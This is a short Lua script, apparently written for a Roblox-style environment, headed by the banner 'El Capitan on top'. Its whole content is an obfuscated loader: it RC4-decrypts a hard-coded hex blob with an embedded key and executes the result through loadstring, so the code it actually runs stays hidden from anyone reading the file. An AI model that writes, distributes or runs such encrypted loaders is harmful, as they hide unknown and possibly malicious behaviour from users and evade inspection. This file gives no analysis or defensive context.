--[[ ⚓ El Capitan on top ]]
local k="fc710afc55a8e7f1f7fb34a1123e3f56b7a3690bf9da65d4273eb764bbabb425"
local d="1bc6bc425b7e6e823b99f2294b94ffcfed70a5fd3a9408a0c8d7315175ca38309162e68a196b506ea9ba393877db983c8f247048f1f5e84a80d5c5e16847906f8703f852c0b1ff9f6fe7f44e634265222eace647b2dbdcf294d824d61c492e1275c2790bc77e17ab8cefe60903661f971bc87f09e59f42fe4c6c2af2b6b6d19e7d6beaf821a0b56b13a599700cd6362a6666f1a913a9e2b953ea7192f7f1f81dac85b700a207158fdb35ca06044b0168e49104745b9a1f44065864847923f9bbacd78f421ac64ca55ce2bf407f625368a8cdf92ff5f8a015190c5a6df84afc972d986df8a948cf8022568e55007d86462353eaceae131a18ea021e154414cf5fe23e20211da6e319fca4cc7b7dfb904a42d089b5719e10c95157ef78b6aa900b87e2"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
